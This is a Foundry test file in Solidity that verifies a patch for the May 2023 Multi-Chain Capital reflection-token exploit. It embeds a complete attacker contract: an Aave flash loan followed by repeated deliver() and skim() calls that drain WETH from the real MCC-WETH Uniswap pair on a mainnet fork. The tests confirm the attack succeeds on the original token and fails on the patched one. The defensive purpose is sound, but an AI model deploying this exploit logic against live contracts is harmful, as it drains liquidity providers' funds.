// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Multi-Chain Capital (May 2023) reflection skim.
//
// The fix (patch/fix.diff): deliver() also subtracts tAmount from _tTotal, so the
// reflection rate _rTotal/_tTotal does not fall. The caller's tokens are burned
// instead of being re-priced onto every other holder, including the Uniswap pair.
// Swaps are unchanged. At this block _rOwned[pair] already exceeds _rTotal, so
// balanceOf(pair) reverts until a large enough transfer; the tests do not read it cold.
// The runtime in patch/runtime/<address>.hex is the patched source compiled with
// the on-chain compiler settings and immutables carried over (build-poc-patch.mjs).
//
// Run: _shared/run_poc.sh 2023-05-MultiChainCapital_exp --match-path test/MultiChainCapital_patch.sol -vv

interface IERC20 {
    function totalSupply() external view returns (uint256);
    function balanceOf(address account) external view returns (uint256);
    function transfer(address to, uint256 amount) external returns (bool);
    function allowance(address owner, address spender) external view returns (uint256);
    function approve(address spender, uint256 amount) external returns (bool);
    function transferFrom(address from, address to, uint256 amount) external returns (bool);
}

interface IAaveFlashloan {
    function flashLoanSimple(
        address receiverAddress,
        address asset,
        uint256 amount,
        bytes calldata params,
        uint16 referralCode
    ) external;
}

interface IUniswapV2Pair {
    function getReserves() external view returns (uint112, uint112, uint32);
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
    function skim(address to) external;
}

interface IUniswapV2Router {
    function factory() external pure returns (address);
    function WETH() external pure returns (address);
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface IMCC is IERC20 {
    function deliver(uint256 amount) external;
    function isExcluded(address account) external returns (bool);
    function isExcludedFromFee(address account) external returns (bool);
    function reflectionFromToken(uint256 tAmount, bool deductTransferFee) external returns (uint256);
    function tokenFromReflection(uint256 rAmount) external returns (uint256);
}

contract MCCAttacker {
    IAaveFlashloan aavePool = IAaveFlashloan(0x87870Bca3F3fD6335C3F4ce8392D69350B4fA4E2);
    IUniswapV2Pair mcc_weth = IUniswapV2Pair(0xDCA79f1f78b866988081DE8a06F92b5e5D316857);
    IMCC mcc = IMCC(0x1a7981D87E3b6a95c1516EB820E223fE979896b3);
    IERC20 weth = IERC20(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
    IUniswapV2Router router = IUniswapV2Router(payable(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D));

    uint256 amount1000 = 1000 ether;
    address excludedFromFeeAddress = 0xfA21382cDF68ccA1B3A7107a8Cc80688eefBEEBc;
    uint256 rOwned;
    uint256 slot9;
    uint256 rTotal;
    uint256 times;

    // Entrypoint (≈ testExploit with cheatcode lines removed).
    function run() public {
        weth.approve(address(aavePool), type(uint256).max);
        aavePool.flashLoanSimple(address(this), address(weth), 600 ether, new bytes(1), 0);
    }

    function getAmountIn(
        uint256 amountOut,
        uint256 reserveIn,
        uint256 reserveOut
    ) internal pure returns (uint256 amountIn) {
        require(amountOut > 0, "UniswapV2Library: INSUFFICIENT_OUTPUT_AMOUNT");
        require(reserveIn > 0 && reserveOut > 0, "UniswapV2Library: INSUFFICIENT_LIQUIDITY");
        uint256 numerator = reserveIn * amountOut * 1000;
        uint256 denominator = (reserveOut - amountOut) * 997;
        amountIn = (numerator / denominator) + 1;
    }

    function getAmountOut(
        uint256 amountIn,
        uint256 reserveIn,
        uint256 reserveOut
    ) internal pure returns (uint256 amountOut) {
        require(amountIn > 0, "UniswapV2Library: INSUFFICIENT_INPUT_AMOUNT");
        require(reserveIn > 0 && reserveOut > 0, "UniswapV2Library: INSUFFICIENT_LIQUIDITY");
        uint256 amountInWithFee = amountIn * 997;
        uint256 numerator = amountInWithFee * reserveOut;
        uint256 denominator = (reserveIn * 1000) + amountInWithFee;
        amountOut = numerator / denominator;
    }

    function executeOperation(
        address, /*asset*/
        uint256, /*amount*/
        uint256, /*premium*/
        address, /*initator*/
        bytes calldata /*params*/
    ) external payable returns (bool) {
        times = 2;
        (uint256 reserve0, uint256 reserve1,) = mcc_weth.getReserves();
        uint256 amountIn = getAmountIn(amount1000 / 100_000 * 10_001, reserve1, reserve0);
        weth.transfer(address(mcc_weth), amountIn);
        mcc_weth.swap(amount1000 / 100_000 * 10_001, 0, address(this), new bytes(0));
        mcc.transfer(excludedFromFeeAddress, 1);
        rTotal = mcc.reflectionFromToken(amount1000, false);
        uint256 attackerBalance = mcc.balanceOf(address(this));
        uint256 attackerROwned = mcc.reflectionFromToken(attackerBalance, false);
        rOwned = attackerROwned;
        times = 2;
        func1f46(10, 1033);

        attackerBalance = mcc.balanceOf(address(this));
        attackerROwned = mcc.reflectionFromToken(attackerBalance, false);
        rOwned = attackerROwned;
        func1f46(10, 1034);

        attackerBalance = mcc.balanceOf(address(this));
        attackerROwned = mcc.reflectionFromToken(attackerBalance, false);
        rOwned = attackerROwned;
        func1f46(10, 1035);

        attackerBalance = mcc.balanceOf(address(this));
        attackerROwned = mcc.reflectionFromToken(attackerBalance, false);
        rOwned = attackerROwned;
        func1f46(10, 1036);
        func1f46(10, 1069);
        func1f46(10, 1046);
        func1f46(4, 1018);
        func21b0(10_000);

        rTotal = mcc.reflectionFromToken(amount1000, false);
        func1f46(10, 1095);
        func1f46(10, 1081);
        func1f46(10, 1066);
        func1f46(10, 1049);
        func1f46(10, 1029);
        func21b0(5000);

        rTotal = mcc.reflectionFromToken(amount1000, false);
        func1f46(10, 1049);
        func1f46(10, 1037);
        func1f46(10, 1023);
        func21b0(500);

        rTotal = mcc.reflectionFromToken(amount1000, false);
        func1f46(6, 1012);

        (reserve0, reserve1,) = mcc_weth.getReserves();
        amountIn = getAmountIn(reserve0 * 9003 / 10_000, reserve1, reserve0);
        weth.transfer(address(mcc_weth), amountIn);
        mcc_weth.swap(reserve0 * 9003 / 10_000, 0, excludedFromFeeAddress, new bytes(0));

        for (uint256 i = 0; i < 15; i++) {
            func1d89(900);
        }

        mcc.approve(address(this), type(uint256).max);
        mcc.transferFrom(address(this), excludedFromFeeAddress, 1);
        for (uint256 i = 0; i < 15; i++) {
            func1d89(900);
        }

        mcc.transferFrom(address(this), excludedFromFeeAddress, 1);
        for (uint256 i = 0; i < 15; i++) {
            func1d89(900);
        }

        mcc.transferFrom(address(this), excludedFromFeeAddress, 1);
        for (uint256 i = 0; i < 7; i++) {
            func1d89(900);
        }

        func1d89(500);
        func1d89(500);
        func1d89(500);
        func1d89(50);
        func19c(900);
        func19c(300);
        func19c(100);
        func19c(20);

        uint256 pairBalance = mcc.balanceOf(address(mcc_weth));
        (reserve0, reserve1,) = mcc_weth.getReserves();
        uint256 amountOut = getAmountOut(pairBalance - reserve0, reserve0, reserve1);
        mcc_weth.swap(0, amountOut, address(this), new bytes(0));
        return true;
    }

    function func1f46(uint256 v0, uint256 v1) internal {
        slot9 = v1;
        uint256 v3 = mcc.tokenFromReflection(rTotal / 100 * v0);
        mcc_weth.swap(v3, 0, address(this), new bytes(1));
        mcc.transfer(excludedFromFeeAddress, 1);
    }

    function func21b0(
        uint256 v0
    ) internal {
        (uint256 reserve0, uint256 reserve1,) = mcc_weth.getReserves();
        uint256 amountIn = getAmountIn(amount1000 / 100_000 * v0, reserve1, reserve0);
        weth.transfer(address(mcc_weth), amountIn);
        mcc_weth.swap(amount1000 / 100_000 * v0, 0, address(this), new bytes(0));
        mcc.transfer(excludedFromFeeAddress, 1);
    }

    function func1d89(
        uint256 v0
    ) internal {
        mcc.deliver(amount1000 * v0 / 1000);
        mcc_weth.skim(excludedFromFeeAddress);
    }

    function func19c(
        uint256 v0
    ) internal {
        mcc.deliver(amount1000 * v0 / 1000);
    }

    function uniswapV2Call(
        address, /*sender*/
        uint256, /*amount0*/
        uint256, /*amount1*/
        bytes calldata /*data*/
    ) external {
        if (times > 5) {
            if (times <= 25) {
                uint256 pairBalance = mcc.balanceOf(address(mcc_weth));
                (uint256 reserve0,,) = mcc_weth.getReserves();
                mcc.deliver((reserve0 - pairBalance) * slot9 / 1000);
                times += 1;
            }
        } else {
            uint256 attackerBalance = mcc.balanceOf(address(this));
            uint256 v14 = mcc.reflectionFromToken(attackerBalance, false);
            uint256 v17 = mcc.tokenFromReflection(v14 - rOwned);
            mcc.deliver(v17);
            uint256 pairBalance = mcc.balanceOf(address(mcc_weth));
            (uint256 reserve0, uint256 reserve1,) = mcc_weth.getReserves();
            uint256 amountIn = getAmountIn(reserve0 - pairBalance, reserve1, reserve0);
            weth.transfer(address(mcc_weth), amountIn * slot9 / 1000);
            times += 1;
        }
    }
}

interface IMCCFixed {
    function balanceOf(address account) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function deliver(uint256 amount) external;
    function uniswapV2Pair() external view returns (address);
}

interface IPairView {
    function getReserves() external view returns (uint112, uint112, uint32);
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
    function token0() external view returns (address);
    function token1() external view returns (address);
}

interface IERC20View {
    function balanceOf(address account) external view returns (uint256);
    function transfer(address to, uint256 amount) external returns (bool);
}

contract MultiChainCapitalPatchTest is Test {
    address constant MCC_ADDR = 0x1a7981D87E3b6a95c1516EB820E223fE979896b3;
    address constant PAIR_ADDR = 0xDCA79f1f78b866988081DE8a06F92b5e5D316857;
    address constant WETH_ADDR = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    string constant PATCHED_RUNTIME = "patch/runtime/0x1a7981d87e3b6a95c1516eb820e223fe979896b3.hex";

    IMCCFixed constant MCC = IMCCFixed(MCC_ADDR);
    IPairView constant PAIR = IPairView(PAIR_ADDR);
    IERC20View constant WETH = IERC20View(WETH_ADDR);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 17_221_445);
        vm.label(MCC_ADDR, "MCC");
        vm.label(PAIR_ADDR, "MCC-WETH");
        vm.label(WETH_ADDR, "WETH");
    }

    function _applyPatch() internal {
        bytes memory code = vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME)));
        vm.etch(MCC_ADDR, code);
    }

    function _attack() internal returns (MCCAttacker attacker) {
        attacker = new MCCAttacker();
        attacker.run();
    }

    /// Control: the unpatched token is drained for about 10.22 WETH.
    function test_vulnerable_deliverSkimDrainsPool() public {
        uint256 poolBefore = WETH.balanceOf(PAIR_ADDR);
        MCCAttacker attacker = _attack();
        uint256 profit = WETH.balanceOf(address(attacker));
        uint256 poolAfter = WETH.balanceOf(PAIR_ADDR);
        emit log_named_decimal_uint("vulnerable: attacker WETH", profit, 18);
        emit log_named_decimal_uint("vulnerable: pool WETH before", poolBefore, 18);
        emit log_named_decimal_uint("vulnerable: pool WETH after", poolAfter, 18);
        assertGt(profit, 10 ether, "vulnerable attack should profit ~10.22 WETH");
        assertLt(poolAfter, poolBefore, "pool should lose WETH");
    }

    /// Same attack against the patched token. deliver() no longer drops the rate,
    /// so the flash swap that needed the pair's MCC balance to inflate reverts.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolWeth = WETH.balanceOf(PAIR_ADDR);
        (uint112 reserve0, uint112 reserve1,) = PAIR.getReserves();
        MCCAttacker attacker = new MCCAttacker();
        vm.expectRevert(bytes("UniswapV2: K"));
        attacker.run();
        assertEq(WETH.balanceOf(PAIR_ADDR), poolWeth, "pool WETH unchanged");
        (uint112 reserve0After, uint112 reserve1After,) = PAIR.getReserves();
        assertEq(reserve0After, reserve0, "MCC reserve unchanged");
        assertEq(reserve1After, reserve1, "WETH reserve unchanged");
        assertEq(WETH.balanceOf(address(attacker)), 0, "attacker gained no WETH");
    }

    /// A buy still settles, and deliver() burns the caller's tokens instead of
    /// inflating the pair or any other holder.
    function test_patched_buyWorksAndDeliverBurns() public {
        _applyPatch();
        assertEq(MCC.uniswapV2Pair(), PAIR_ADDR, "patch targets the exploited pair");
        assertEq(PAIR.token0(), MCC_ADDR, "token0 is MCC");

        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        deal(WETH_ADDR, alice, 2 ether);
        deal(WETH_ADDR, bob, 2 ether);

        uint256 aliceMcc = _buy(alice, 2 ether);
        uint256 bobMcc = _buy(bob, 2 ether);
        emit log_named_uint("patched: alice MCC", aliceMcc);
        emit log_named_uint("patched: bob MCC", bobMcc);
        assertGt(aliceMcc, 0, "alice received MCC");
        assertGt(bobMcc, 0, "bob received MCC");

        uint256 pairMcc = MCC.balanceOf(PAIR_ADDR);
        (uint112 reserve0, uint112 reserve1,) = PAIR.getReserves();
        assertEq(uint256(reserve0), pairMcc, "pair balance matches the reserve after the buys");
        uint256 supplyBefore = MCC.totalSupply();

        uint256 burnAmt = aliceMcc / 2;
        vm.prank(alice);
        MCC.deliver(burnAmt);

        uint256 aliceAfter = MCC.balanceOf(alice);
        uint256 bobAfter = MCC.balanceOf(bob);
        uint256 pairAfter = MCC.balanceOf(PAIR_ADDR);
        emit log_named_uint("patched: alice MCC after deliver", aliceAfter);
        emit log_named_uint("patched: bob MCC after deliver", bobAfter);
        emit log_named_uint("patched: pair MCC after deliver", pairAfter);
        emit log_named_uint("patched: supply after", MCC.totalSupply());
        uint256 paid = aliceMcc - aliceAfter;
        assertEq(pairAfter, pairMcc, "deliver must not inflate the pair");
        assertEq(bobAfter, bobMcc, "deliver must not reflect onto another holder");
        // Integer rate keeps bob and the pair flat; alice's debit is the burn
        // less a rounding remainder (here about 0.6% of the burned amount).
        assertLe(paid, burnAmt, "alice does not pay more than she burned");
        assertGt(paid, burnAmt * 99 / 100, "alice pays at least 99% of the burned amount");
        assertEq(MCC.totalSupply(), supplyBefore - burnAmt, "supply falls by the burned amount");
        (uint112 reserve0After, uint112 reserve1After,) = PAIR.getReserves();
        assertEq(reserve0After, reserve0, "deliver does not move MCC reserves");
        assertEq(reserve1After, reserve1, "deliver does not move WETH reserves");
    }

    function _buy(address buyer, uint256 wethIn) internal returns (uint256 received) {
        (uint112 reserve0, uint112 reserve1,) = PAIR.getReserves();
        uint256 amountOut = _getAmountOut(wethIn, uint256(reserve1), uint256(reserve0));
        vm.startPrank(buyer);
        WETH.transfer(PAIR_ADDR, wethIn);
        PAIR.swap(amountOut, 0, buyer, "");
        vm.stopPrank();
        received = MCC.balanceOf(buyer);
    }

    function _getAmountOut(uint256 amountIn, uint256 reserveIn, uint256 reserveOut) internal pure returns (uint256) {
        uint256 amountInWithFee = amountIn * 997;
        return (amountInWithFee * reserveOut) / (reserveIn * 1000 + amountInWithFee);
    }
}
